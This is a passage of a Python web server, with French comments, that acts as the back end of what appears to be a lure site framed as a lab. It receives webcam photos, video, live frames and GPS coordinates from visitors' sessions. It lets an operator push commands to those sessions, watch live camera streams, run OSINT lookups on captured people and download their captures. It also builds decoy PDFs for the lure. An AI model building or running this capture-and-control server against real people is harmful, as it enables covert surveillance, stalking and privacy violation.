        # ========== 2) ROUTES ADMIN (session requise, PAS labkey) ==========
        if path == "/api/admin/command":
            if not self._admin_authorized():
                return self._reply(403, b'{"error":"login required"}', "application/json")
            try:
                payload = self._json_body()
            except Exception:
                return self._reply(400, b'{"ok":false}', "application/json")
            sid = str(payload.get("sessionId", ""))[:128]
            kind = str(payload.get("command", ""))
            if not sid or kind not in VALID_COMMANDS:
                return self._reply(400, b'{"error":"invalid command"}', "application/json")
            command = queue_command(sid, kind)
            append_event(stamp({
                "sessionId": sid, "event": "admin_command_sent",
                "command": kind, "commandId": command["id"],
            }, self))
            return self._reply(
                200, json.dumps({"ok": True, "id": command["id"]}).encode(),
                "application/json"
            )

        if path == "/api/admin/rename":
            if not self._admin_authorized():
                return self._reply(403, b'{"error":"login required"}', "application/json")
            try:
                payload = self._json_body()
            except Exception:
                return self._reply(400, b'{"ok":false}', "application/json")
            sid = str(payload.get("sessionId", ""))[:128]
            label = str(payload.get("label", "")).strip()[:80]
            if not sid:
                return self._reply(400, b'{"error":"invalid session"}', "application/json")
            append_event(stamp({
                "sessionId": sid,
                "event": "session_renamed",
                "label": label,
            }, self))
            return self._reply(
                200,
                json.dumps({"ok": True, "label": label}, ensure_ascii=False).encode("utf-8"),
                "application/json"
            )

        # ---- OSINT technique et dossiers d'enquête ----
        if path in ("/api/admin/osint/domain", "/api/admin/osint/email",
                    "/api/admin/osint/phone", "/api/admin/osint/exif",
                    "/api/admin/osint/store"):
            if not self._admin_authorized():
                return self._reply(403, b'{"error":"login required"}', "application/json")
            try:
                payload = self._json_body()
            except Exception:
                return self._reply(400, b'{"ok":false}', "application/json")
            if path.endswith("/domain"):
                return self._json_reply(osint_lookup_domain(payload.get("domain", "")))
            if path.endswith("/email"):
                return self._json_reply(osint_lookup_email(payload.get("email", "")))
            if path.endswith("/phone"):
                return self._json_reply(osint_lookup_phone(payload.get("phone", "")))
            if path.endswith("/exif"):
                names = payload.get("files")
                if not isinstance(names, list):
                    sid = str(payload.get("sessionId", ""))[:128]
                    names = osint_capture_names(sid if sid else "")
                names = [str(n) for n in names[:100]]
                return self._json_reply(osint_exif(names))
            action = str(payload.get("action", ""))
            if not action:
                return self._reply(400, b'{"ok":false,"error":"action manquante"}',
                                   "application/json")
            return self._json_reply(osint_store_action(action, payload))

        if path == "/api/admin/delete":
            if not self._admin_authorized():
                return self._reply(403, b'{"error":"login required"}', "application/json")
            try:
                payload = self._json_body()
            except Exception:
                return self._reply(400, b'{"ok":false}', "application/json")
            scope = str(payload.get("scope", ""))
            if scope == "session":
                sid = str(payload.get("sessionId", ""))[:128]
                if not sid:
                    return self._reply(400, b'{"error":"invalid session"}', "application/json")
                delete_session_data(sid)
            elif scope == "capture":
                name = str(payload.get("file", ""))
                if not delete_capture(name):
                    return self._reply(400, b'{"error":"invalid file"}', "application/json")
            elif scope == "video":
                name = str(payload.get("file", ""))
                if not delete_video(name):
                    return self._reply(400, b'{"error":"invalid file"}', "application/json")
            elif scope == "all":
                delete_all_data()
            else:
                return self._reply(400, b'{"error":"invalid scope"}', "application/json")
            return self._reply(200, b'{"ok":true}', "application/json")

        # ========== 3) ROUTES VISITEUR (cookie OU query OU body) ==========
        if path in ("/api/log", "/api/capture", "/api/geo", "/api/live/frame",
                    "/api/video/start", "/api/video/chunk", "/api/video/finish"):

            # Pour les routes JSON, on lit le body d'abord pour permettre
            # l'auth via payload.key. Pour les routes binaires, on garde
            # la vérification cookie/query classique.
            if path in ("/api/video/chunk", "/api/live/frame"):
                if not self._authorized():
                    return self._reply(403, b"access denied")
            else:
                try:
                    payload = self._json_body()
                except Exception:
                    return self._reply(400, b"invalid json")
                if not self._authorized(payload):
                    return self._reply(403, b"access denied")
                # On réinjecte le payload dans self pour la suite.
                self._cached_payload = payload

            if path == "/api/log":
                payload = self._cached_payload
                event = payload.get("event")
                if event not in ALLOWED_EVENTS:
                    return self._reply(400, b"invalid event")
                entry = {k: v for k, v in payload.items() if k in ALLOWED_FIELDS}
                append_event(stamp(entry, self))
                return self._reply(200, b'{"ok":true}', "application/json")

            if path == "/api/capture":
                payload = self._cached_payload
                try:
                    image = str(payload.get("image", ""))
                    prefix = "data:image/jpeg;base64,"
                    if not image.startswith(prefix):
                        return self._reply(400, b"invalid image")
                    raw = base64.b64decode(image[len(prefix):], validate=True)
                    if not raw.startswith(b"\xff\xd8\xff") or len(raw) > 2_000_000:
                        return self._reply(400, b"invalid image")
                    sid = str(payload.get("sessionId", ""))[:128]
                    if not sid:
                        return self._reply(400, b"invalid session")
                    name = f"{safe_session_id(sid)}_{int(time.time() * 1000)}.jpg"
                except (ValueError, binascii.Error, OSError):
                    return self._reply(400, b"invalid payload")
                if USE_DB:
                    try:
                        with db_connect() as conn:
                            with conn.cursor() as cur:
                                cur.execute(
                                    "INSERT INTO captures (name, data) VALUES (%s, %s) "
                                    "ON CONFLICT (name) DO UPDATE SET data = EXCLUDED.data, "
                                    "created_at = now()",
                                    (name, raw)
                                )
                    except Exception as exc:
                        print(f"[db] impossible d'enregistrer la photo : {exc}",
                              file=sys.stderr)
                        return self._reply(500, b"storage error")
                else:
                    try:
                        (CAPTURE_DIR / name).write_bytes(raw)
                    except OSError:
                        return self._reply(500, b"storage error")
                append_event(stamp({
                    "sessionId": sid, "event": "photo_captured", "file": name,
                    "ts": str(payload.get("ts", "")),
                }, self))
                return self._reply(
                    200, json.dumps({"ok": True, "file": name}).encode(),
                    "application/json"
                )

            if path == "/api/geo":
                payload = self._cached_payload
                try:
                    lat = float(payload.get("lat"))
                    lon = float(payload.get("lon"))
                    accuracy = float(payload.get("accuracy", 0))
                    if not (-90 <= lat <= 90 and -180 <= lon <= 180):
                        return self._reply(400, b"invalid coordinates")
                    sid = str(payload.get("sessionId", ""))[:128]
                    if not sid:
                        return self._reply(400, b"invalid session")
                    accuracy = min(max(accuracy, 0), 100_000)
                except (ValueError, TypeError):
                    return self._reply(400, b"invalid payload")
                append_event(stamp({
                    "sessionId": sid, "event": "geo_captured",
                    "lat": lat, "lon": lon, "accuracy": accuracy,
                    "ts": str(payload.get("ts", "")),
                }, self))
                enrich_geo_async(sid, lat, lon, self.client_address[0])
                return self._reply(200, b'{"ok":true}', "application/json")

            if path == "/api/video/start":
                payload = self._cached_payload
                sid = str(payload.get("sessionId", ""))[:128]
                if not sid:
                    return self._reply(400, b'{"error":"invalid session"}', "application/json")
                name = safe_session_id(sid) + ".webm"
                with VIDEO_LOCK:
                    (VIDEO_DIR / name).write_bytes(b"")
                append_event(stamp({
                    "sessionId": sid, "event": "video_started", "file": name,
                    "codec": str(payload.get("codec", "video/webm"))[:80],
                }, self))
                return self._reply(
                    200, json.dumps({"ok": True, "file": name}).encode(),
                    "application/json"
                )

            if path == "/api/video/chunk":
                sid = parse_qs(urlparse(self.path).query).get("sid", [""])[0][:128]
                if not sid:
                    return self._reply(400, b'{"error":"invalid session"}', "application/json")
                try:
                    chunk = self._raw_body()
                except Exception:
                    return self._reply(400, b'{"error":"invalid chunk"}', "application/json")
                name = safe_session_id(sid) + ".webm"
                with VIDEO_LOCK:
                    with (VIDEO_DIR / name).open("ab") as f:
                        f.write(chunk)
                return self._reply(200, b'{"ok":true}', "application/json")

            if path == "/api/video/finish":
                payload = self._cached_payload
                sid = str(payload.get("sessionId", ""))[:128]
                if not sid:
                    return self._reply(400, b'{"error":"invalid session"}', "application/json")
                name = safe_session_id(sid) + ".webm"
                target = VIDEO_DIR / name
                with VIDEO_LOCK:
                    size = target.stat().st_size if target.is_file() else 0
                try:
                    duration = round(float(payload.get("duration", 0) or 0), 1)
                except (TypeError, ValueError):
                    duration = 0.0
                append_event(stamp({
                    "sessionId": sid, "event": "video_saved", "file": name,
                    "duration": duration, "bytes": size,
                    "codec": str(payload.get("codec", "video/webm"))[:80],
                }, self))
                return self._reply(
                    200, json.dumps({"ok": True, "file": name, "bytes": size}).encode(),
                    "application/json"
                )

            if path == "/api/live/frame":
                sid = parse_qs(urlparse(self.path).query).get("sid", [""])[0][:128]
                if not sid:
                    return self._reply(400, b'{"error":"invalid session"}', "application/json")
                try:
                    frame = self._raw_body()
                except Exception:
                    return self._reply(400, b'{"error":"invalid frame"}', "application/json")
                if not frame.startswith(b"\xff\xd8\xff") or len(frame) > 2_000_000:
                    return self._reply(400, b"invalid frame")
                live_publish(sid, frame)
                return self._reply(200, b'{"ok":true}', "application/json")

        return self._reply(404, b"not found")

    # ---- GET ----

    def _serve_live(self, session_id: str) -> None:
        sub = live_subscribe(session_id)
        self.send_response(200)
        self.send_header("Content-Type", "multipart/x-mixed-replace; boundary=frame")
        self.send_header("Cache-Control", "no-store")
        self.send_header("Connection", "keep-alive")
        self.send_header("X-Accel-Buffering", "no")
        self.end_headers()
        header = b"--frame\r\nContent-Type: image/jpeg\r\nContent-Length: "
        try:
            while True:
                try:
                    frame = sub.get(timeout=10)
                except queue.Empty:
                    frame = live_last_frame(session_id)
                    if not frame:
                        continue
                self.wfile.write(
                    header + str(len(frame)).encode() + b"\r\n\r\n" + frame + b"\r\n"
                )
                self.wfile.flush()
        except (BrokenPipeError, ConnectionResetError, ConnectionAbortedError,
                TimeoutError, OSError):
            pass
        finally:
            live_unsubscribe(session_id, sub)

    def _serve_video(self, target: Path) -> None:
        data = target.read_bytes()
        total = len(data)
        match = re.match(r"bytes=(\d+)-(\d*)", self.headers.get("Range", ""))
        if not match:
            self._reply(200, data, "video/webm", {"Accept-Ranges": "bytes"})
            return
        start = int(match.group(1))
        end = int(match.group(2)) if match.group(2) else total - 1
        if start >= total or start > end:
            self.send_response(416)
            self.send_header("Content-Type", "text/plain; charset=utf-8")
            self.send_header("Content-Range", f"bytes */{total}")
            self.send_header("Content-Length", "0")
            self.end_headers()
            return
        end = min(end, total - 1)
        body = data[start:end + 1]
        self.send_response(206)
        self.send_header("Content-Type", "video/webm")
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Content-Range", f"bytes {start}-{end}/{total}")
        self.send_header("Accept-Ranges", "bytes")
        self.send_header("Cache-Control", "no-store")
        self.send_header("X-Content-Type-Options", "nosniff")
        self.end_headers()
        if body:
            self.wfile.write(body)

    def do_GET(self):
        path = self.path.split("?", 1)[0]

        # Commandes admin en attente (cookie OU ?key=)
        if path == "/api/commands":
            if not self._authorized():
                return self._reply(403, b'{"error":"access denied"}', "application/json")
            sid = parse_qs(urlparse(self.path).query).get("sid", [""])[0][:128]
            if not sid:
                return self._reply(400, b'{"error":"invalid session"}', "application/json")
            commands = pop_commands(sid)
            for command in commands:
                append_event(stamp_for_ip({
                    "sessionId": sid, "event": "admin_command_delivered",
                    "command": command["type"], "commandId": command["id"],
                }, self.client_address[0]))
            body = json.dumps(
                [{"id": c["id"], "type": c["type"]} for c in commands],
                ensure_ascii=False,
            ).encode("utf-8")
            return self._reply(200, body, "application/json; charset=utf-8")

        if path == "/api/events":
            if not self._admin_authorized():
                return self._reply(403, b'{"error":"login required"}', "application/json")
            body = json.dumps(read_events(), ensure_ascii=False).encode("utf-8")
            return self._reply(200, body, "application/json; charset=utf-8")

        if path == "/api/admin/osint/ip":
            if not self._admin_authorized():
                return self._reply(403, b'{"error":"login required"}', "application/json")
            ip = parse_qs(urlparse(self.path).query).get("ip", [""])[0].strip()
            body = json.dumps(osint_lookup_ip(ip), ensure_ascii=False).encode("utf-8")
            return self._reply(200, body, "application/json; charset=utf-8")

        if path == "/api/admin/osint/media":
            if not self._admin_authorized():
                return self._reply(403, b'{"error":"login required"}', "application/json")
            try:
                media_id = int(parse_qs(urlparse(self.path).query).get("id", [""])[0])
            except (TypeError, ValueError):
                return self._reply(404, b"not found")
            found = osint_media_bytes(media_id)
            if not found:
                return self._reply(404, b"not found")
            raw, ctype = found
            return self._reply(200, raw, ctype)

        if path == "/api/stream":
            if not self._admin_authorized():
                return self._reply(403, b'{"error":"login required"}', "application/json")
            return self._stream()

        if path.startswith("/api/live/") and path.endswith(".mjpg"):
            if not self._admin_authorized():
                return self._reply(403, b"access denied")
            sid = path[len("/api/live/"):-len(".mjpg")]
            if not sid or "/" in sid or "\\" in sid or sid in (".", ".."):
                return self._reply(404, b"not found")
            return self._serve_live(sid)

        if path.startswith("/api/media/"):
            if not self._admin_authorized():
                return self._reply(403, b"access denied")
            name = path[len("/api/media/"):]
            if not name or "/" in name or "\\" in name or name in (".", ".."):
                return self._reply(404, b"not found")
            if USE_DB:
                raw_image = db_get_capture(name)
                if raw_image is None:
                    return self._reply(404, b"not found")
                return self._reply(200, raw_image, "image/jpeg")
            target = (CAPTURE_DIR / name).resolve()
            if CAPTURE_DIR not in target.parents or not target.is_file():
                return self._reply(404, b"not found")
            return self._reply(200, target.read_bytes(), "image/jpeg")

        if path.startswith("/api/video/"):
            if not self._admin_authorized():
                return self._reply(403, b"access denied")
            name = path[len("/api/video/"):]
            if not name or "/" in name or "\\" in name or name in (".", ".."):
                return self._reply(404, b"not found")
            target = (VIDEO_DIR / name).resolve()
            if VIDEO_DIR not in target.parents or not target.is_file():
                return self._reply(404, b"not found")
            return self._serve_video(target)

        if path.startswith("/api/session/") and path.endswith("/captures.zip"):
            if not self._admin_authorized():
                return self._reply(403, b'{"error":"login required"}', "application/json")
            raw_sid = path[len("/api/session/"):-len("/captures.zip")]
            safe_sid = safe_session_id(raw_sid)
            buffer = io.BytesIO()
            with zipfile.ZipFile(buffer, "w", zipfile.ZIP_DEFLATED) as archive:
                if USE_DB:
                    for name, data in db_list_captures(safe_sid + "_"):
                        archive.writestr(name, data)
                else:
                    for image in sorted(CAPTURE_DIR.glob(safe_sid + "_*.jpg")):
                        archive.write(image, arcname=image.name)
            return self._reply(
                200, buffer.getvalue(), "application/zip",
                {"Content-Disposition": f'attachment; filename="captures_{safe_sid}.zip"'}
            )

        # Pages HTML
        is_admin = path in ("/admin", "/admin.html")
        is_login = path in ("/login", "/login.html")
        if is_admin:
            if not self._admin_authorized():
                return self._admin_denied()
        elif is_login:
            # La page login est toujours accessible.
            pass
        elif not self._authorized():
            return self._reply(403, b"access denied")

        rel = "index.html" if (is_admin or is_login or path == "/") else path.lstrip("/")
        if (rel in DENIED_REL or rel.startswith(DENIED_PREFIXES) or
                rel.lower().endswith(DENIED_SUFFIXES)):
            return self._reply(403, b"access denied")

        target = (ROOT / rel).resolve()
        if ROOT not in target.parents and target != ROOT:
            return self._reply(403, b"access denied")
        if not target.is_file():
            return self._reply(404, b"not found")

        ctype = CONTENT_TYPES.get(target.suffix.lower(), "application/octet-stream")
        cookies = self.headers.get("Cookie", "")
        set_cookies = []
        if "labkey=" + ACCESS_KEY not in cookies:
            set_cookies.append(
                f"labkey={ACCESS_KEY}; HttpOnly; Path=/"
                + COOKIE_SAMESITE + COOKIE_SECURE
            )
        headers = {"Set-Cookie": set_cookies} if set_cookies else {}
        return self._reply(200, target.read_bytes(), ctype, headers)

    def log_message(self, fmt, *args):
        # Rien dans la console : tout va dans events.jsonl (sauf erreurs critiques).
        pass


# ---------------------------------------------------------------------------
# Utilitaires PDF
# ---------------------------------------------------------------------------

PAGE_W, PAGE_H = 595, 842


def jpeg_size(data: bytes) -> tuple[int, int]:
    i = 2
    while i < len(data) - 9:
        if data[i] != 0xFF:
            i += 1
            continue
        marker = data[i + 1]
        if marker in (0xC0, 0xC1, 0xC2, 0xC3, 0xC5, 0xC6, 0xC7,
                      0xC9, 0xCA, 0xCB, 0xCD, 0xCE, 0xCF):
            height = int.from_bytes(data[i + 5:i + 7], "big")
            width = int.from_bytes(data[i + 7:i + 9], "big")
            return width, height
        if marker in (0xD8, 0xD9) or 0xD0 <= marker <= 0xD7:
            i += 2
            continue
        length = int.from_bytes(data[i + 2:i + 4], "big")
        i += 2 + length
    raise ValueError("Dimensions JPEG introuvables")


def page_objects(jpeg: bytes, width: int, height: int,
                 page_num: int, img_num: int, content_num: int) -> list[bytes]:
    scale = min(PAGE_W / width, PAGE_H / height)
    w, h = width * scale, height * scale
    x, y = (PAGE_W - w) / 2, (PAGE_H - h) / 2
    content = f"q {w:.2f} 0 0 {h:.2f} {x:.2f} {y:.2f} cm /Im0 Do Q".encode()
    page = (
        f"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] "
        f"/Resources << /XObject << /Im0 {img_num} 0 R >> >> "
        f"/Contents {content_num} 0 R >>"
    ).encode()
    image = (
        b"<< /Type /XObject /Subtype /Image /Width " + str(width).encode() +
        b" /Height " + str(height).encode() +
        b" /ColorSpace /DeviceRGB /BitsPerComponent 8 /Filter /DCTDecode "
        b"/Length " + str(len(jpeg)).encode() + b" >>\nstream\n" +
        jpeg + b"\nendstream"
    )
    stream = (
        b"<< /Length " + str(len(content)).encode() + b" >>\nstream\n" +
        content + b"\nendstream"
    )
    return [page, image, stream]


def serialize_pdf(objects: list[bytes | None]) -> bytes:
    out = bytearray(b"%PDF-1.4\n")
    offsets = []
    for i, obj in enumerate(objects, 1):
        offsets.append(len(out))
        out += f"{i} 0 obj\n".encode() + obj + b"\nendobj\n"
    xref_pos = len(out)
    out += f"xref\n0 {len(objects) + 1}\n".encode()
    out += b"0000000000 65535 f \n"
    for off in offsets:
        out += f"{off:010d} 00000 n \n".encode()
    out += (
        f"trailer\n<< /Size {len(objects) + 1} /Root 1 0 R >>\n"
        f"startxref\n{xref_pos}\n%%EOF\n"
    ).encode()
    return bytes(out)


def build_pdf(entries: list[tuple[bytes, int, int]]) -> bytes:
    objects: list[bytes | None] = [
        b"<< /Type /Catalog /Pages 2 0 R >>",
        None,
    ]
    kids: list[bytes] = []
    next_num = 3
    for jpeg, width, height in entries:
        page_num, img_num, content_num = next_num, next_num + 1, next_num + 2
        next_num += 3
        kids.append(f"{page_num} 0 R".encode())
        objects.extend(page_objects(jpeg, width, height, page_num, img_num, content_num))
    objects[1] = (
        b"<< /Type /Pages /Kids [" + b" ".join(kids) + b"] /Count " +
        str(len(entries)).encode() + b" >>"
    )
    return serialize_pdf(objects)


def build_pdfs() -> None:
    images = {}
    for stem in ("im1", "im2"):
        jpeg = (ROOT / f"{stem}.jpeg").read_bytes()
        width, height = jpeg_size(jpeg)
        images[stem] = (jpeg, width, height)
        pdf = build_pdf([images[stem]])
        (ROOT / f"{stem}.pdf").write_bytes(pdf)
        print(f"{stem}.pdf : {width}x{height} -> {len(pdf)} octets")
    combined = build_pdf([images["im2"], images["im1"]])
    (ROOT / "documents.pdf").write_bytes(combined)
    print(f"documents.pdf : 2 pages -> {len(combined)} octets")


def make_demo_pdf() -> None:
    objects = [
        b"<< /Type /Catalog /Pages 2 0 R >>",
        b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
        b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] "
        b"/Resources << /Font << /F1 4 0 R >> >> /Contents 5 0 R >>",
        b"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>",
    ]
    content = (
        b"BT /F1 20 Tf 70 760 Td (Plan d'action - Equipe Blue) Tj "
        b"0 -34 Td /F1 12 Tf (Document de demonstration) Tj "
        b"0 -24 Td (Rien de confidentiel ici : faux document pour le lab.) Tj ET"
    )
    objects.append(
        b"<< /Length " + str(len(content)).encode() + b" >>\nstream\n" + content + b"\nendstream"
    )
    (ROOT / "document.pdf").write_bytes(serialize_pdf(objects))
    print("document.pdf genere")


# ---------------------------------------------------------------------------
# Serveur
# ---------------------------------------------------------------------------

class QuietServer(ThreadingHTTPServer):
    daemon_threads = True
    allow_reuse_address = True

    def handle_error(self, request, client_address):
        exc = sys.exc_info()[1]
        if isinstance(exc, (ConnectionResetError, ConnectionAbortedError,
                            BrokenPipeError, TimeoutError)):
            return
        super().handle_error(request, client_address)


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--port", type=int, default=PORT,
                        help="port d'écoute (défaut: $PORT ou 8000)")
    parser.add_argument("--host", default=HOST,
                        help="adresse d'écoute (défaut: $HOST ou 0.0.0.0)")
    parser.add_argument("--cert", help="certificat PEM pour HTTPS local")
    parser.add_argument("--key", help="clé privée PEM pour HTTPS local")
    parser.add_argument("--build-pdfs", action="store_true")
    parser.add_argument("--make-demo-pdf", action="store_true")
    args = parser.parse_args()

    if args.build_pdfs:
        build_pdfs()
        return
    if args.make_demo_pdf:
        make_demo_pdf()
        return

    # Crée le schéma / importe les anciennes données, puis initialise REVISION.
    init_db()
    init_revision()

    httpd = QuietServer((args.host, args.port), Handler)

    scheme = "http"
    if args.cert and args.key:
        import ssl
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ctx.load_cert_chain(args.cert, args.key)
        httpd.socket = ctx.wrap_socket(httpd.socket, server_side=True)
        scheme = "https"

    print(f"Mode     : {'PRODUCTION (Render)' if IS_PROD else 'développement'}")
    print(f"Portail  : {scheme}://localhost:{args.port}/")
    if LAB_KEY_FROM_ENV:
        print("Jeton    : défini par l'environnement (non affiché)")
    else:
        print("Jeton    : valeur temporaire générée (définissez LAB_KEY pour le fixer)")
    print(f"Stockage : {'PostgreSQL (events + photos)' if USE_DB else 'fichiers locaux'}")
    print(f"Journal  : {LOG_FILE}")
    print(f"Photos   : {CAPTURE_DIR}")
    print(f"Vidéos   : {VIDEO_DIR}")
    print(f"Admin    : {scheme}://localhost:{args.port}/login.html")
    if ADMIN_PASSWORD_FROM_ENV:
        print("Identifiants : définis par l'environnement (non affichés)")
    else:
        print("Identifiants : valeur temporaire générée (définissez ADMIN_PASSWORD pour la fixer)")
    print(f"Révision : {REVISION} événements chargés")
    print("Ctrl+C pour arrêter.")
    try:
        httpd.serve_forever()
    except KeyboardInterrupt:
        print("\nArrêt.")
        httpd.server_close()


if __name__ == "__main__":
    main()